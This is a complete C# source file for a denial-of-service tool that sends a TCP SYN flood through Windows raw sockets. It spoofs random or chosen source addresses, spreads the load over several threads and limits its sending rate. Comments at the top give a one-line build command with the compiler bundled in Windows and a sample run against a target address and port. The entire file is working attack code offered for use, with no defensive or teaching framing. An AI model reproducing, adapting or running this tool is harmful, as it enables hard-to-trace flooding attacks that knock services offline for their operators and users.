// synflood_cs.cs - TCP SYN flood, spoofed source, Windows raw socket.
// Builds with the C# compiler that ships in every Windows install:
//     C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /target:exe /out:synflood.exe synflood_cs.cs
// Run as Administrator:
//     synflood.exe 10.0.0.5 443 8 60000 rand 64
//
// Same packet layout and checksums as synflood.rs. This file exists because a
// box without MSVC Build Tools can still produce a working exe in one command.
//
// Args: <dst-ip> <dst-port> [threads=4] [pps=20000] [spoof=rand|IPv4] [ttl=64]

using System;
using System.Net;
using System.Runtime.InteropServices;
using System.Threading;

class SynFlood
{
    [StructLayout(LayoutKind.Sequential)]
    struct WSADATA
    {
        public ushort wVersion;
        public ushort wHighVersion;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 257)] public string szDescription;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 129)] public string szSystemStatus;
        public ushort iMaxSockets;
        public ushort iMaxUdpDg;
        public IntPtr lpVendorInfo;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct SockAddrIn
    {
        public ushort sin_family;
        public ushort sin_port;
        public uint sin_addr;
        [MarshalAs(UnmanagedType.ByValArray, SizeConst = 8)] public byte[] sin_zero;
    }

    [DllImport("ws2_32.dll")] static extern int WSAStartup(ushort ver, out WSADATA data);
    [DllImport("ws2_32.dll", SetLastError = true)] static extern IntPtr socket(int af, int type, int proto);
    [DllImport("ws2_32.dll", SetLastError = true)] static extern int setsockopt(IntPtr s, int level, int name, ref int val, int len);
    [DllImport("ws2_32.dll", SetLastError = true)] static extern int sendto(IntPtr s, byte[] buf, int len, int flags, ref SockAddrIn to, int tolen);
    [DllImport("ws2_32.dll")] static extern int closesocket(IntPtr s);
    [DllImport("ws2_32.dll")] static extern int WSAGetLastError();

    const int AF_INET = 2;
    const int SOCK_RAW = 3;
    const int IPPROTO_RAW = 255;
    const int IPPROTO_IP = 0;
    const int IP_HDRINCL = 2;
    const int SOL_SOCKET = 0xffff;
    const int SO_SNDBUF = 0x1001;

    static volatile bool stop = false;
    static long sent = 0;
    static long errs = 0;

    static uint rngState;

    static uint NextRand()
    {
        uint x = rngState;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        rngState = x;
        unchecked { return x * 0x2545F491; }
    }

    static ushort Checksum(byte[] data, int offset, int len)
    {
        uint sum = 0;
        int i = 0;
        while (i + 1 < len)
        {
            sum += (uint)((data[offset + i] << 8) | data[offset + i + 1]);
            i += 2;
        }
        if (i < len) sum += (uint)(data[offset + i] << 8);
        while ((sum >> 16) != 0) sum = (sum & 0xffff) + (sum >> 16);
        return (ushort)~sum;
    }

    static byte[] BuildSyn(uint src, uint dst, ushort sport, ushort dport, uint seq, byte ttl)
    {
        byte[] p = new byte[40];
        p[0] = 0x45;
        p[2] = 0x00; p[3] = 0x28;
        p[4] = (byte)(seq >> 24); p[5] = (byte)(seq >> 16);
        p[6] = 0x40; p[7] = 0x00;
        p[8] = ttl;
        p[9] = 6;
        p[12] = (byte)(src >> 24); p[13] = (byte)(src >> 16); p[14] = (byte)(src >> 8); p[15] = (byte)src;
        p[16] = (byte)(dst >> 24); p[17] = (byte)(dst >> 16); p[18] = (byte)(dst >> 8); p[19] = (byte)dst;
        ushort ipck = Checksum(p, 0, 20);
        p[10] = (byte)(ipck >> 8); p[11] = (byte)ipck;

        p[20] = (byte)(sport >> 8); p[21] = (byte)sport;
        p[22] = (byte)(dport >> 8); p[23] = (byte)dport;
        p[24] = (byte)(seq >> 24); p[25] = (byte)(seq >> 16); p[26] = (byte)(seq >> 8); p[27] = (byte)seq;
        p[32] = 0x50;
        p[33] = 0x02;
        p[34] = 0xFA; p[35] = 0xF0; // window 64240

        byte[] pseudo = new byte[32];
        Array.Copy(p, 12, pseudo, 0, 8);
        pseudo[8] = 0; pseudo[9] = 6;
        pseudo[10] = 0; pseudo[11] = 20;
        Array.Copy(p, 20, pseudo, 12, 20);
        ushort tcpck = Checksum(pseudo, 0, 32);
        p[36] = (byte)(tcpck >> 8); p[37] = (byte)tcpck;
        return p;
    }

    static uint ParseIp(string s)
    {
        byte[] b = IPAddress.Parse(s).GetAddressBytes();
        return ((uint)b[0] << 24) | ((uint)b[1] << 16) | ((uint)b[2] << 8) | b[3];
    }

    static void Worker(object arg)
    {
        object[] a = (object[])arg;
        uint dst = (uint)a[0];
        ushort dport = (ushort)a[1];
        uint perThread = (uint)a[2];
        bool fixedSpoof = (bool)a[3];
        uint fixedSrc = (uint)a[4];
        byte ttl = (byte)a[5];
        int id = (int)a[6];

        IntPtr s = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        if (s == new IntPtr(-1))
        {
            Console.WriteLine("[t" + id + "] socket() failed err=" + WSAGetLastError() + " (need Administrator)");
            return;
        }
        int one = 1, sbuf = 4 * 1024 * 1024;
        setsockopt(s, IPPROTO_IP, IP_HDRINCL, ref one, 4);
        setsockopt(s, SOL_SOCKET, SO_SNDBUF, ref sbuf, 4);

        SockAddrIn dstSa = new SockAddrIn();
        dstSa.sin_family = AF_INET;
        dstSa.sin_port = (ushort)IPAddress.HostToNetworkOrder((short)dport);
        dstSa.sin_addr = dst;
        dstSa.sin_zero = new byte[8];

        uint burst = perThread / 20; if (burst < 1) burst = 1;
        long slotTicks = (long)(burst * (10000000L / perThread > 0 ? 10000000L / Math.Max(1, perThread) : 1));
        long next = DateTime.Now.Ticks;
        long local = 0;

        while (!stop)
        {
            long now = DateTime.Now.Ticks;
            if (now < next) Thread.Sleep(TimeSpan.FromTicks(next - now));
            next += Math.Max(1, slotTicks);

            for (uint i = 0; i < burst && !stop; i++)
            {
                uint src;
                if (fixedSpoof) src = fixedSrc;
                else
                {
                    uint r1 = NextRand(), r2 = NextRand(), r3 = NextRand();
                    src = ((1 + (r1 % 223)) << 24) | ((r2 & 0xff) << 16) | ((r3 & 0xff) << 8) | (1 + ((r1 >> 8) % 254));
                }
                ushort sport = (ushort)(1024 + (NextRand() % 64000));
                byte[] pkt = BuildSyn(src, dst, sport, dport, NextRand(), ttl);
                int rc = sendto(s, pkt, pkt.Length, 0, ref dstSa, Marshal.SizeOf(typeof(SockAddrIn)));
                if (rc == -1) Interlocked.Increment(ref errs);
                else if (++local >= 2048) { Interlocked.Add(ref sent, local); local = 0; }
            }
            Interlocked.Add(ref sent, local);
            local = 0;
        }
        closesocket(s);
    }

    static int Main(string[] args)
    {
        if (args.Length < 2)
        {
            Console.WriteLine("usage: synflood.exe <dst-ip> <dst-port> [threads] [pps] [spoof=rand|ip] [ttl]");
            return 2;
        }
        uint dst = ParseIp(args[0]);
        ushort dport = ushort.Parse(args[1]);
        int threads = args.Length > 2 ? int.Parse(args[2]) : 4;
        uint pps = args.Length > 3 ? uint.Parse(args[3]) : 20000;
        string spoof = args.Length > 4 ? args[4] : "rand";
        byte ttl = args.Length > 5 ? byte.Parse(args[5]) : (byte)64;

        WSADATA wsa;
        if (WSAStartup(0x0202, out wsa) != 0) { Console.WriteLine("WSAStartup failed"); return 1; }

        Console.CancelKeyPress += delegate(object o, ConsoleCancelEventArgs e) { e.Cancel = true; stop = true; };
        Console.WriteLine("[*] target " + args[0] + ":" + dport + " threads=" + threads + " pps=" + pps + " spoof=" + spoof + " ttl=" + ttl);
        Console.WriteLine("[*] raw socket, needs Administrator. ctrl-c to stop.\n");

        Thread[] ts = new Thread[threads];
        for (int i = 0; i < threads; i++)
        {
            bool fixedSpoof = !spoof.Equals("rand", StringComparison.OrdinalIgnoreCase);
            uint fixedSrc = fixedSpoof ? ParseIp(spoof) : 0;
            rngState = (uint)(Environment.TickCount ^ (i * 7919 + 1));
            object[] arg = new object[] { dst, dport, pps / (uint)threads, fixedSpoof, fixedSrc, ttl, i };
            ts[i] = new Thread(new ParameterizedThreadStart(Worker));
            ts[i].IsBackground = true;
            ts[i].Start(arg);
        }

        DateTime t0 = DateTime.Now;
        while (!stop)
        {
            Thread.Sleep(1000);
            double sec = (DateTime.Now - t0).TotalSeconds;
            long p = Interlocked.Read(ref sent);
            Console.WriteLine(string.Format("{0,6:F0}s sent={1,12} {2,8:F0} pps errors={3}", sec, p, p / sec, Interlocked.Read(ref errs)));
        }
        Console.WriteLine("\n[=] total " + Interlocked.Read(ref sent) + " packets, " + Interlocked.Read(ref errs) + " errors");
        return 0;
    }
}
